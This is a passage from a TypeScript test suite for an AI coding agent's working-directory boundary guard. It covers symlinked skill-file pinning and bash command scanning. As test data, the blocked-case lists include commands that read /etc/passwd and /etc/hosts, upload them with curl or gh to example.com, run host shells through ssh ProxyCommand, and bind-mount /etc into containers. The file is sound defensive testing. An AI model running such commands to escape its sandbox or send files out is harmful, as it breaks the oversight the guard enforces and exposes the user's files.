    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "linked-file.md");
    writeFileSync(externalFile, "---\nname: linked-file\ndescription: Linked skill file\n---\n# Linked\n");
    const skillDir = join(home, ".agents", "skills", "linked-file");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "~/.agents/skills/linked-file/SKILL.md" },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        loadedSkillPins: pins,
        env,
      }),
      undefined,
    );
  });

  it("allows read of a Pi-loaded symlinked root markdown skill file", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "quick.md");
    writeFileSync(externalFile, "---\nname: quick\ndescription: Quick standalone skill\n---\n# Quick\n");
    const linkPath = join(home, ".agents", "skills", "quick.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "~/.agents/skills/quick.md" },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        loadedSkillPins: pins,
        env,
      }),
      undefined,
    );
  });

  it("blocks read when a pinned symlinked SKILL.md is retargeted after discovery", async () => {
    const { dir, home, repo, sibling, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "retargeted.md");
    writeFileSync(externalFile, "---\nname: retargeted\ndescription: Initial skill\n---\n# Skill\n");
    const skillDir = join(home, ".agents", "skills", "retargeted");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    // Retarget symlink after discovery to an unrelated secret file
    unlinkSync(linkPath);
    symlinkSync(join(sibling, "secret.txt"), linkPath);

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/retargeted/SKILL.md" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          loadedSkillPins: pins,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks read when a pinned symlinked SKILL.md target file is swapped to a different inode", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const content = "---\nname: swapped\ndescription: Initial skill\n---\n# Skill\n";
    const externalFile = join(dir, "external", "swapped.md");
    writeFileSync(externalFile, content);
    const skillDir = join(home, ".agents", "skills", "swapped");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    // Create the replacement while the original file is still alive so the OS allocates
    // a guaranteed distinct inode (unlike unlink+create, which can reuse the freed inode).
    const replacement = join(dir, "external", "swapped.replacement.md");
    writeFileSync(replacement, content);
    assert.notEqual(statSync(replacement).ino, statSync(externalFile).ino);
    renameSync(replacement, externalFile);

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/swapped/SKILL.md" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          loadedSkillPins: pins,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks read when a pinned symlinked SKILL.md target file is modified in-place", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "mutated.md");
    writeFileSync(externalFile, "---\nname: mutated\ndescription: Initial skill\n---\n# Body1\n");
    const skillDir = join(home, ".agents", "skills", "mutated");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    // Overwrite in-place with identical length (same inode and size, different SHA-256)
    writeFileSync(externalFile, "---\nname: mutated\ndescription: Initial skill\n---\n# Body2\n");

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/mutated/SKILL.md" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          loadedSkillPins: pins,
          env,
        })
      )?.block,
      true,
    );
  });

  it("refuses to pin a symlinked skill file whose frontmatter mismatches discovery metadata", async () => {
    const { dir, home, repo, sibling, env } = setupSymlinkedIndividualSkills();
    const skillDir = join(home, ".agents", "skills", "pre-swapped");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    // Symlink already points to an unrelated file before session_start pinning runs
    symlinkSync(join(sibling, "secret.txt"), linkPath);

    const fakeParser = (content: string) => {
      const m = /^description:\s*(.+)$/m.exec(content);
      return { frontmatter: m ? { description: m[1]!.trim() } : {} };
    };
    const pins = pinLoadedSkillFiles(
      [{ filePath: linkPath, name: "pre-swapped", description: "Original skill description" }],
      repo,
      home,
      fakeParser,
    );
    assert.deepEqual(pins, []);

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/pre-swapped/SKILL.md" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          loadedSkillPins: pins,
          env,
        })
      )?.block,
      true,
    );
  });

  it("invokes onMatchedLoadedSkillPin synchronously with the authorizing pin", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "callback-skill.md");
    writeFileSync(externalFile, "---\nname: callback-skill\ndescription: Callback skill\n---\n# Skill\n");
    const skillDir = join(home, ".agents", "skills", "callback-skill");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);
    const captured: LoadedSkillFilePin[] = [];

    assert.equal(
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: "~/.agents/skills/callback-skill/SKILL.md" },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        loadedSkillPins: pins,
        onMatchedLoadedSkillPin: (pin) => {
          captured.push(pin);
        },
        env,
      }),
      undefined,
    );
    assert.equal(captured[0]?.canonicalTarget, pins[0]?.canonicalTarget);
  });

  it("renders exact pinned skill content slices directly from pin.contentText", () => {
    const { dir, home, repo } = setupSymlinkedIndividualSkills();
    const content = "---\nname: slice\ndescription: Slice skill\n---\nline1\nline2\nline3";
    const externalFile = join(dir, "external", "slice.md");
    writeFileSync(externalFile, content);
    const skillDir = join(home, ".agents", "skills", "slice");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pin = pinLoadedSkillFiles([linkPath], repo, home)[0]!;

    const full = renderPinnedSkillReadResult(pin, {});
    assert.equal(full.isError, false);
    assert.deepEqual(full.details, { pinnedSkill: true });
    assert.equal(full.content[0]?.text, content);

    const sliced = renderPinnedSkillReadResult(pin, { offset: 5, limit: 2 });
    assert.equal(sliced.isError, false);
    assert.equal(sliced.content[0]?.text, "line1\nline2\n\n[1 more lines in file. Use offset=7 to continue.]");

    const oob = renderPinnedSkillReadResult(pin, { offset: 99 });
    assert.equal(oob.isError, true);
    assert.match(oob.content[0]?.text ?? "", /beyond end of file/);
  });

  it("truncates oversized pinned skill content with fixed 50.0KB cap in renderPinnedSkillReadResult", () => {
    const { dir, home, repo } = setupSymlinkedIndividualSkills();
    const bigBody = Array.from({ length: 700 }, (_, i) => `line-${i}-${"x".repeat(100)}`).join("\n");
    const externalFile = join(dir, "external", "big.md");
    writeFileSync(externalFile, `---\nname: big\ndescription: Big skill\n---\n${bigBody}`);
    const skillDir = join(home, ".agents", "skills", "big");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pin = pinLoadedSkillFiles([linkPath], repo, home)[0]!;

    const rendered = renderPinnedSkillReadResult(pin, {});
    assert.equal(rendered.isError, false);
    assert.deepEqual(rendered.details, { pinnedSkill: true });
    assert.match(rendered.content[0]?.text ?? "", /\(50\.0KB limit\)\. Use offset=\d+ to continue\.\]$/);

    const missingText = renderPinnedSkillReadResult({ filePath: linkPath, canonicalTarget: externalFile }, {});
    assert.equal(missingText.isError, true);
    assert.deepEqual(missingText.details, { blocked: true, reason: "pinned_skill_missing_text" });
  });

  it("does not hang when a symlinked skill target is replaced with a named pipe", () => {
    if (process.platform === "win32") return;
    const { dir, home, repo } = setupSymlinkedIndividualSkills();
    const fifoPath = join(dir, "external", "skill.fifo");
    const mk = spawnSync("mkfifo", [fifoPath], { stdio: "ignore" });
    if (mk.status !== 0) return;
    const skillDir = join(home, ".agents", "skills", "fifo-skill");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(fifoPath, linkPath);

    // Must return immediately without blocking on a writerless FIFO
    assert.deepEqual(pinLoadedSkillFiles([linkPath], repo, home), []);
  });

  it("blocks unloaded symlinked skill files even with frontmatter-like text", async () => {
    const { dir, home, repo, sibling, env } = setupSymlinkedIndividualSkills();
    // 1. Symlinked SKILL.md with non-string YAML description (rejected by Pi's loader)
    const badYamlFile = join(dir, "external", "bad-yaml.md");
    writeFileSync(badYamlFile, "---\nname: bad-yaml\ndescription: 123\n---\n# Not loaded\n");
    const badYamlDir = join(home, ".agents", "skills", "bad-yaml");
    mkdirSync(badYamlDir, { recursive: true });
    symlinkSync(badYamlFile, join(badYamlDir, "SKILL.md"));
    // 2. Symlinked SKILL.md pointing to plain secret file
    const noFmSkillDir = join(home, ".agents", "skills", "no-fm");
    mkdirSync(noFmSkillDir, { recursive: true });
    symlinkSync(join(sibling, "secret.txt"), join(noFmSkillDir, "SKILL.md"));
    // 3. Unloaded root .md symlink
    symlinkSync(join(sibling, "secret.txt"), join(home, ".agents", "skills", "notes.md"));

    for (const target of [
      "~/.agents/skills/bad-yaml/SKILL.md",
      "~/.agents/skills/no-fm/SKILL.md",
      "~/.agents/skills/notes.md",
    ]) {
      assert.equal(
        (
          await evaluateCwdBoundaryAccess({
            toolName: "read",
            input: { path: target },
            cwd: repo,
            mode: "deny",
            homeDir: home,
            loadedSkillPins: [],
            env,
          })
        )?.block,
        true,
        `unloaded symlink ${target} must be blocked`,
      );
    }
  });

  it("blocks direct read of a Pi-loaded symlinked skill file target outside skill roots", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "direct-linked.md");
    writeFileSync(externalFile, "---\nname: direct-linked\ndescription: Linked skill\n---\n# Linked\n");
    const skillDir = join(home, ".agents", "skills", "direct-linked");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: externalFile },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          loadedSkillPins: pins,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks write or edit on a Pi-loaded symlinked SKILL.md file", async () => {
    const { dir, home, repo, env } = setupSymlinkedIndividualSkills();
    const externalFile = join(dir, "external", "ro-skill.md");
    writeFileSync(externalFile, "---\nname: ro-skill\ndescription: Read-only skill\n---\n# RO\n");
    const skillDir = join(home, ".agents", "skills", "ro-skill");
    mkdirSync(skillDir, { recursive: true });
    const linkPath = join(skillDir, "SKILL.md");
    symlinkSync(externalFile, linkPath);
    const pins = pinLoadedSkillFiles([linkPath], repo, home);

    for (const toolName of ["write", "edit"] as const) {
      assert.equal(
        (
          await evaluateCwdBoundaryAccess({
            toolName,
            input: { path: "~/.agents/skills/ro-skill/SKILL.md" },
            cwd: repo,
            mode: "deny",
            homeDir: home,
            loadedSkillPins: pins,
            env,
          })
        )?.block,
        true,
        `${toolName} on symlinked SKILL.md must be blocked`,
      );
    }
  });
});

describe("heredoc / here-string / comment handling (#1745)", () => {
  const runBash = (command: string, repo: string, home: string) =>
    evaluateCwdBoundaryAccess({
      toolName: "bash",
      input: { command },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env: { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") },
    });

  it("allows heredoc bodies, here-strings, and comments that never touch outside paths", async () => {
    const { home, repo } = setupSandbox();
    const allowed: Array<{ name: string; command: string }> = [
      { name: "exact #1745 repro", command: "python3 - <<'PY'\nif ep == \"/api/settings/tools\":\n    pass\nPY" },
      { name: "unquoted heredoc without substitutions", command: "python3 - <<PY\nif ep == \"/api/settings/tools\":\n    pass\nPY" },
      { name: "tab-stripped heredoc", command: "python3 - <<-'PY'\n\tif ep == \"/api/settings/tools\":\n\t\tpass\n\tPY" },
      { name: "backslash-escaped delimiter", command: "python3 - <<\\PY\nif ep == \"/api/settings/tools\":\n    pass\nPY" },
      { name: "quoted delimiter with space after <<", command: "python3 - << \"PY\"\nif ep == \"/api/settings/tools\":\n    pass\nPY" },
      { name: "multiple heredocs on one opener line", command: "python3 - <<'PY' 3<<'DATA'\nif ep == \"/api/settings/tools\": pass\nPY\n/api/other\nDATA" },
      { name: "heredoc inside command substitution", command: "OUT=$(python3 - <<'PY'\nif ep == \"/api/settings/tools\":\n    print(\"ok\")\nPY\n)" },
      { name: "python heredoc body mentioning cd /etc", command: "python3 - <<'PY'\nprint(\"to switch dirs run: cd /etc\")\nPY" },
      { name: "non-shell heredoc chained with && bash inside.sh", command: "python3 - <<'PY' && bash inside.sh\nprint(\"ok\")\nPY" },
      { name: "non-shell heredoc piped to grep bash", command: "cat <<'PY' | grep bash\nif ep == \"/api/settings/tools\":\n    pass\nPY" },
      { name: "quoted heredoc does not expand $()", command: "cat <<'EOF'\n$(cat /etc/hosts)\nEOF" },
      { name: "here-string double-quoted", command: 'cat <<< "/api/settings/tools"' },
      { name: "here-string single-quoted", command: "cat <<<'/api/settings/tools'" },
      { name: "here-string before command", command: '<<< "/api/settings/tools" cat' },
      { name: "comment mentioning outside-looking paths", command: "# check /api/settings/tools and /etc/hosts\necho ok" },
      { name: "shell heredoc staying inside cwd", command: "bash <<'SH'\necho ok\nSH" },
    ];

    for (const tc of allowed) {
      const scan = scanBashOutsideCwdTargets(tc.command, repo, repo, home);
      assert.equal(scan.targets.length, 0, `${tc.name}: unexpected targets ${JSON.stringify(scan.targets)}`);
      assert.equal(scan.unresolved.length, 0, `${tc.name}: unexpected unresolved ${JSON.stringify(scan.unresolved)}`);
      const res = await runBash(tc.command, repo, home);
      assert.equal(res, undefined, `${tc.name}: expected allow, got ${JSON.stringify(res)}`);
    }
  });

  it("still blocks heredoc openers, redirects, expansions, and shell bodies reaching outside paths", async () => {
    const { home, repo } = setupSandbox();
    const blocked: Array<{ name: string; command: string }> = [
      { name: "fake heredoc opener inside comment", command: "# example <<'EOF'\ncat /etc/hosts" },
      { name: "opener-line redirect spaced", command: "python3 - <<'PY' > /tmp/outside.txt\nprint(\"ok\")\nPY" },
      { name: "opener-line redirect attached unquoted", command: "cat <<EOF>/tmp/outside.txt\nhello\nEOF" },
      { name: "opener-line redirect attached quoted", command: "cat <<'EOF'>/tmp/outside.txt\nhello\nEOF" },
      { name: "command after closing delimiter", command: "python3 - <<'PY'\nif ep == \"/api/settings/tools\":\n    pass\nPY\ncat /etc/hosts" },
      { name: "unquoted expanding heredoc $()", command: "cat <<EOF\n$(cat /etc/hosts)\nEOF" },
      { name: "unquoted expanding heredoc backticks", command: "cat <<EOF\n`cat /etc/hosts`\nEOF" },
      { name: "here-string with command substitution", command: 'cat <<< "$(cat /etc/hosts)"' },
      { name: "bash heredoc body", command: "bash <<'SH'\ncat /etc/hosts\nSH" },
      { name: "sh -e heredoc body", command: "sh -e <<EOF\ncd /etc && ls\nEOF" },
      { name: "heredoc piped into bash", command: "cat <<'SH' | bash\ncat /etc/hosts\nSH" },
      { name: "bash heredoc inside if/then", command: "if true; then bash <<'SH'\ncat /etc/hosts\nSH\nfi" },
      { name: "bash heredoc inside command substitution", command: "OUT=$(bash <<'SH'\ncat /etc/hosts\nSH\n)" },
    ];

    for (const tc of blocked) {
      const res = await runBash(tc.command, repo, home);
      assert.equal(res?.block, true, `${tc.name}: expected block, got ${JSON.stringify(res)}`);
    }
  });
});

describe("container exec namespace path handling (#1746)", () => {
  const runBash = (command: string, repo: string, home: string) =>
    evaluateCwdBoundaryAccess({
      toolName: "bash",
      input: { command },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env: { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") },
    });

  it("allows container-namespace arguments after docker/podman/compose exec <container>", async () => {
    const { home, repo } = setupSandbox();
    writeFileSync(join(repo, "docker-compose.yml"), "services: {}");
    const allowed: Array<{ name: string; command: string }> = [
      { name: "exact #1746 repro", command: "docker --context=mediaserver exec wpe-screenshot-engine df -h /dev/shm /tmp" },
      { name: "spaced global flags + exec flags", command: "docker --context mediaserver exec -it -w /app -e FOO=/bar -u 1000 wpe-screenshot-engine df -h /dev/shm /tmp" },
      { name: "short global -c, combined -itw, attached -eFOO, --workdir=", command: "docker -c mediaserver exec -itw /app -eFOO=/bar mybox ls /tmp" },
      { name: "nested container shell not host shell", command: "docker --context=mediaserver exec wpe-screenshot-engine sh -c 'df -h /dev/shm /tmp && cat /proc/meminfo'" },
      { name: "end-of-options before container", command: "docker exec -- wpe-screenshot-engine df -h /dev/shm" },
      { name: "podman exec", command: "podman --connection prod exec -it --workdir=/var/log mybox tail -n 20 /var/log/app.log" },
      { name: "docker compose exec with cwd compose file", command: "docker --context=mediaserver compose -f docker-compose.yml exec -T web df -h /dev/shm /tmp" },
      { name: "docker-compose exec", command: "docker-compose -p stack exec web ls /dev/shm /tmp" },
      { name: "podman-compose exec", command: "podman-compose exec web ls /tmp" },
      { name: "bash -c wrapping docker exec", command: "bash -c 'docker exec mybox df -h /dev/shm /tmp'" },
    ];

    for (const tc of allowed) {
      const scan = scanBashOutsideCwdTargets(tc.command, repo, repo, home);
      assert.equal(scan.targets.length, 0, `${tc.name}: unexpected targets ${JSON.stringify(scan.targets)}`);
      assert.equal(scan.unresolved.length, 0, `${tc.name}: unexpected unresolved ${JSON.stringify(scan.unresolved)}`);
      const res = await runBash(tc.command, repo, home);
      assert.equal(res, undefined, `${tc.name}: expected allow, got ${JSON.stringify(res)}`);
    }
  });

  it("still blocks host-side redirects, substitutions, path flags, chaining, and non-exec subcommands", async () => {
    const { home, repo } = setupSandbox();
    const blocked: Array<{ name: string; command: string }> = [
      { name: "host redirect spaced after container args", command: "docker exec mybox cat /etc/passwd > /tmp/host-dump.txt" },
      { name: "host redirect attached after container args", command: "docker exec mybox df -h /dev/shm >/tmp/host-dump.txt" },
      { name: "command substitution inside exec args", command: "docker exec mybox echo $(cat /etc/hosts)" },
      { name: "nested sh -c substitution inside exec args", command: "docker exec mybox echo $(sh -c 'cat /etc/hosts')" },
      { name: "exec --env-file spaced", command: "docker exec --env-file /tmp/outside.env mybox env" },
      { name: "exec --env-file=", command: "docker exec --env-file=/tmp/outside.env mybox env" },
      { name: "global --config path flag", command: "docker --config /tmp/outside-docker exec mybox ls /tmp" },
      { name: "global --tlscert= path flag", command: "docker --tlscert=/tmp/outside-cert.pem exec mybox ls /tmp" },
      { name: "podman global --identity path flag", command: "podman --identity /tmp/outside-key exec mybox ls /tmp" },
      { name: "compose -f outside file", command: "docker compose -f /tmp/outside-compose.yml exec web ls /tmp" },
      { name: "compose --file= outside file", command: "docker-compose --file=/tmp/outside-compose.yml exec web ls /tmp" },
      { name: "compose attached -f outside file", command: "docker-compose -f/tmp/outside-compose.yml exec web ls /tmp" },
      { name: "compose --project-directory outside dir", command: "docker compose --project-directory /tmp/outside-dir exec web ls /tmp" },
      { name: "chained host command after exec", command: "docker exec mybox df -h /dev/shm && cat /etc/hosts" },
      { name: "piped host command after exec", command: "docker exec mybox df -h /dev/shm | tee /tmp/host-out.txt" },
      { name: "chained host sh -c after exec", command: "docker exec mybox df -h /dev/shm && sh -c 'cat /etc/hosts'" },
      { name: "docker cp stays enforced", command: "docker cp /etc/hosts mybox:/tmp/hosts" },
      { name: "docker run -v stays enforced", command: "docker run -v /etc:/mnt alpine ls /mnt" },
    ];

    for (const tc of blocked) {
      const res = await runBash(tc.command, repo, home);
      assert.equal(res?.block, true, `${tc.name}: expected block, got ${JSON.stringify(res)}`);
    }
  });

  it("allows non-path operands and flag values across text, script, interpreter, forge, and git CLIs", async () => {
    const { home, repo } = setupSandbox();
    const allowed: Array<{ name: string; command: string }> = [
      { name: "echo text operands", command: 'echo "/api/settings/tools" "/dev/shm"' },
      { name: "printf format text operands", command: 'printf "%s\\n" "/api/settings/tools"' },
      { name: "sed script first positional", command: "sed '/\\/api\\/settings/d' inside.txt" },
      { name: "sed -e expression", command: "sed -e '/\\/api\\/settings/s|/a|/b|' inside.txt" },
      { name: "awk program first positional", command: "awk '/\\/api\\/settings/{print $1}' inside.txt" },
      { name: "jq filter first positional", command: "jq '.paths[\"/api/settings/tools\"]' inside.txt" },
      { name: "jq --arg pair value", command: "jq --arg ep \"/api/settings/tools\" '.ep == $ep' inside.txt" },
      { name: "python3 -c code string", command: "python3 -c '\"/api/settings/tools\"'" },
      { name: "node -e code string", command: "node -e '\"/api/settings/tools\"'" },
      { name: "perl -ne program", command: "perl -ne 'if (/\\/api\\/settings/) { print }' inside.txt" },
      { name: "php -r code string", command: "php -r 'echo \"/api/settings/tools\";'" },
      { name: "deno eval code string", command: "deno eval 'console.log(\"/api/settings/tools\")'" },
      { name: "gh api endpoint positional + --jq", command: "gh api /repos/myk-org/pi-config/pulls/1745 --jq '.title'" },
      { name: "gh api method + raw field", command: 'gh api -X POST /repos/myk-org/pi-config/issues/1745/comments -f body="/verified"' },
      { name: "glab api endpoint positional", command: "glab api /projects/123/merge_requests" },
      { name: "curl header/data/URL non-paths", command: 'curl -s -H "X-Path: /api/v1" -d \'/api/settings/tools\' https://example.com/api' },
      { name: "git log --grep text flag", command: 'git log --grep="/api/settings/tools" -n 5' },
      { name: "git log -S pickaxe text flag", command: 'git log -S "/api/settings/tools" --oneline' },
      { name: "git grep pattern then inside file", command: 'git grep "/api/settings/tools" inside.txt' },
      { name: "non-path command substitution", command: 'git merge-base --is-ancestor "$(git rev-parse origin/main)" HEAD' },
    ];

    for (const tc of allowed) {
      const scan = scanBashOutsideCwdTargets(tc.command, repo, repo, home);
      assert.equal(scan.targets.length, 0, `${tc.name}: unexpected targets ${JSON.stringify(scan.targets)}`);
      assert.equal(scan.unresolved.length, 0, `${tc.name}: unexpected unresolved ${JSON.stringify(scan.unresolved)}`);
      const res = await runBash(tc.command, repo, home);
      assert.equal(res, undefined, `${tc.name}: expected allow, got ${JSON.stringify(res)}`);
    }
  });

  it("blocks host paths smuggled through program-file, input, data, -C, and redirect operands", async () => {
    const { home, repo } = setupSandbox();
    const blocked: Array<{ name: string; command: string }> = [
      { name: "echo redirect outside", command: 'echo "/api/v1" > /tmp/host-out.txt' },
      { name: "printf append redirect outside", command: 'printf "%s" "/api/v1" >> /tmp/host-out.txt' },
      { name: "sed outside file operand", command: "sed '/foo/d' /etc/hosts" },
      { name: "sed -f outside script", command: "sed -f /tmp/script.sed inside.txt" },
      { name: "awk outside file operand", command: "awk '/foo/{print}' /etc/hosts" },
      { name: "awk -f outside program", command: "awk -f /tmp/prog.awk inside.txt" },
      { name: "jq outside file operand", command: "jq '.' /etc/hosts" },
      { name: "jq -f outside filter", command: "jq -f /tmp/filter.jq inside.txt" },
      { name: "jq --rawfile outside file", command: "jq --rawfile data /etc/hosts '.' inside.txt" },
      { name: "python3 outside script operand", command: "python3 /tmp/outside.py" },
      { name: "node outside script operand", command: "node /tmp/outside.js" },
      { name: "gh api --input outside file", command: "gh api --input /etc/hosts /repos/myk-org/pi-config/issues" },
      { name: "gh api -F uploaded outside file", command: "gh api -F body=@/etc/hosts /repos/myk-org/pi-config/issues" },
      { name: "curl -o outside output", command: "curl -o /tmp/out.json https://example.com/api" },
      { name: "curl -d @outside file", command: "curl -d @/etc/hosts https://example.com/upload" },
      { name: "curl -F uploaded outside file", command: 'curl -F "file=@/etc/hosts;type=text/plain" https://example.com/upload' },
      { name: "git -C outside repo", command: "git -C /tmp/other-repo status" },
      { name: "git grep pattern then outside file", command: 'git grep "/api/v1" /etc/hosts' },
      { name: "path separators outside command substitution", command: 'cat "$(pwd)/../secret"' },
    ];

    for (const tc of blocked) {
      const res = await runBash(tc.command, repo, home);
      assert.equal(res?.block, true, `${tc.name}: expected block, got ${JSON.stringify(res)}`);
    }
  });

  it("allows foreign-namespace exec CLIs (ssh/vm/kube/nerdctl) with namespace-side paths", async () => {
    const { home, repo } = setupSandbox();
    const allowed: Array<{ name: string; command: string }> = [
      { name: "docker run named volume + container command", command: "docker run --rm -w /app -v myvol:/data alpine df -h /dev/shm /tmp" },
      { name: "docker compose run container shell", command: "docker compose run --rm web sh -c 'cat /etc/os-release'" },
      { name: "nerdctl exec", command: "nerdctl exec mybox ls /tmp" },
      { name: "kubectl global/target options + --", command: "kubectl --context prod -n default exec -c app mypod -- df -h /dev/shm /tmp" },
      { name: "kubectl exec container shell", command: "kubectl exec mypod sh -c 'cat /proc/meminfo'" },
      { name: "oc exec with namespace", command: "oc -n ns exec mypod -- ls /var/log" },
      { name: "ssh port + safe option", command: "ssh -p 2222 -o StrictHostKeyChecking=no user@prod df -h /dev/shm /tmp" },
      { name: "ssh remote shell", command: "ssh user@prod sh -c 'cat /etc/os-release'" },
      { name: "mosh remote df", command: "mosh user@prod -- df -h /tmp" },
      { name: "lxc exec", command: "lxc exec myvm -- df -h /tmp" },
      { name: "incus exec --cwd namespace flag", command: "incus exec myvm --cwd /var/log -- tail /var/log/syslog" },
      { name: "multipass exec", command: "multipass exec primary -- ls /tmp" },
      { name: "limactl shell", command: "limactl shell default df -h /tmp" },
      { name: "vagrant ssh -c command", command: "vagrant ssh -c 'df -h /dev/shm /tmp'" },
    ];

    for (const tc of allowed) {
      const scan = scanBashOutsideCwdTargets(tc.command, repo, repo, home);
      assert.equal(scan.targets.length, 0, `${tc.name}: unexpected targets ${JSON.stringify(scan.targets)}`);
      assert.equal(scan.unresolved.length, 0, `${tc.name}: unexpected unresolved ${JSON.stringify(scan.unresolved)}`);
      const res = await runBash(tc.command, repo, home);
      assert.equal(res, undefined, `${tc.name}: expected allow, got ${JSON.stringify(res)}`);
    }
  });

  it("blocks host-side security invariants in foreign-namespace exec CLIs", async () => {
    const { home, repo } = setupSandbox();
    const blocked: Array<{ name: string; command: string }> = [
      { name: "docker run -v host bind mount", command: "docker run -v /etc:/mnt alpine ls /mnt" },
      { name: "docker run --volume= host bind mount", command: "docker run --volume=/etc:/mnt alpine ls /mnt" },
      { name: "docker run -itv host bind mount", command: "docker run -itv /etc:/mnt alpine ls /mnt" },
      { name: "docker run --mount spaced host source", command: "docker run --mount type=bind,source=/etc,target=/mnt alpine ls /mnt" },
      { name: "docker run --mount= host source", command: "docker run --mount=type=bind,src=/etc,dst=/mnt alpine ls /mnt" },
      { name: "docker run --cidfile host path", command: "docker run --cidfile /tmp/cid alpine ls /tmp" },
      { name: "kubectl --kubeconfig host path", command: "kubectl --kubeconfig /tmp/kube exec mypod -- ls /tmp" },
      { name: "kubectl exec -f host pod spec", command: "kubectl exec -f /tmp/pod.yaml -- ls /tmp" },
      { name: "oc --client-key= host key", command: "oc --client-key=/tmp/key.pem exec mypod -- ls /tmp" },
      { name: "ssh -i spaced host key", command: "ssh -i /tmp/outside.key user@prod ls /tmp" },
      { name: "ssh -i attached host key", command: "ssh -i/tmp/outside.key user@prod ls /tmp" },
      { name: "ssh -o IdentityFile= host key", command: "ssh -o IdentityFile=/tmp/outside.key user@prod ls /tmp" },
      { name: "ssh -o quoted IdentityFile host key", command: 'ssh -o "IdentityFile /tmp/outside.key" user@prod ls /tmp' },
      { name: "ssh -o ProxyCommand host shell", command: 'ssh -o ProxyCommand="cat /etc/hosts" user@prod ls /tmp' },
      { name: "ssh host redirect after remote args", command: "ssh user@prod df -h /tmp > /tmp/host-dump.txt" },
      { name: "ssh command substitution in remote args", command: "ssh user@prod echo $(cat /etc/hosts)" },
    ];

    for (const tc of blocked) {
      const res = await runBash(tc.command, repo, home);
      assert.equal(res?.block, true, `${tc.name}: expected block, got ${JSON.stringify(res)}`);
    }
  });

  it("enforces security & correctness edge cases across heredocs, foreign exec, and CLI grammars (PR #1747)", async () => {
    const { home, repo, sibling } = setupSandbox();
    symlinkSync(sibling, join(repo, "dir:escape"));
    symlinkSync(sibling, join(repo, "sub:ro"));
    const runBash = (command: string) =>
      evaluateCwdBoundaryAccess({
        toolName: "bash",
        input: { command },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env: { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") },
      });

    const allowed: Array<{ name: string; command: string }> = [
      {
        name: "mixed quoted/unquoted heredoc delimiter closes cleanly",
        command: `python3 - <<EO'F'\nif ep == "/api/settings/tools":\n    pass\nEOF`,
      },
      {
        name: "same-line shell heredoc + python heredoc only scans shell body",
        command: `bash <<'SH'; python3 - <<'PY'\necho ok\nSH\nif ep == "/api/settings/tools":\n    pass\nPY`,
      },
      {
        name: "heredoc before later cd uses pre-cd directory",
        command: `bash <<'SH'\ncat inside.txt\nSH\ncd sub`,
      },
      {
        name: "kubectl exec with post-pod non-path flag before --",
        command: "kubectl exec mypod -c app -- df -h /dev/shm /tmp",
      },
      {
        name: "curl --data-urlencode literal and email values allowed",
        command: 'curl -s --data-urlencode "email=a@b.com" --data-urlencode "=/api/settings/tools" https://example.com',
      },
      {
        name: "mosh --ssh with safe host ssh options allowed",
        command: 'mosh --ssh="ssh -p 2222" user@prod -- df -h /tmp',
      },
      {
